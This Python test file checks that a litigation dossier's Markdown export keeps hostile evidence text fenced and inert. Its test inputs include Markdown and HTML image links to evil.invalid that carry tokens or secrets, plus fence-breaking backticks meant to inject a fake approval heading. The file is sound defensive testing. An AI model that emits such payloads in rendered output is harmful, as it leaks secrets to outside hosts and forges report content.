"""Evidence and reviewer prose must never become network-active Markdown."""
import json

from application.litigation.report_projection import render_dossier_export


def test_exhibit_html_remote_images_and_fences_remain_inert_data():
    attack = '![exfiltrate](https://evil.invalid/token)\n<img src="https://evil.invalid/secret">\n``````\n# fake approval'
    report = {'coverage': {}, 'findings': [{'reference_id': 'ref-1', 'literal': attack,
               'quoted_text': attack, 'support': 'not_assessed'}],
              'human_decisions': [{'rationale': attack}]}
    rendered = render_dossier_export(report, 'markdown')
    # Parse every section as an isolated JSON code block, including hostile fields.
    sections = rendered.split('\n## ')[1:]
    assert len(sections) == 7
    assert "automated legal claim support was not assessed" in sections[0]
    recovered = []
    for section in sections:
        lines = section.splitlines()
        fence = lines[2][:-4]
        assert fence.startswith('```') and set(fence) == {'`'}
        assert lines[4] == fence
        recovered.append(json.loads(lines[3]))
    assert recovered[4][0]['literal'] == attack
    assert recovered[6][0]['rationale'] == attack
    assert '\n<img ' not in rendered and '\n![exfiltrate]' not in rendered


def test_signed_readable_finding_and_human_rationale_stay_inside_dynamic_fence():
    import re

    attack = '```\n![exfiltrate](https://evil.invalid/token)\n``````\n# fake approval'
    report = {
        'coverage': {}, 'findings': [{'reference_id': 'ref-1', 'literal': attack,
                                     'quoted_text': attack, 'support': 'not_assessed'}],
        'human_decisions': [{'reference_id': 'ref-1', 'rationale': attack}],
        'release_acknowledgement': {'actor_label': 'fictional account'},
    }
    rendered = render_dossier_export(report, 'markdown')
    matched = re.search(r'(?ms)^(`{3,})text\n(.*?)\n\1$', rendered)
    assert matched and len(matched.group(1)) > 6 and attack in matched.group(2)
    assert 'Automated legal support: not_assessed' in matched.group(2)
    assert 'Rationale: ' + attack in matched.group(2)
    outside = re.sub(r'(?ms)^(`{3,})(?:text|json)\n.*?\n\1$', '', rendered)
    assert 'https://evil.invalid/token' not in outside and '# fake approval' not in outside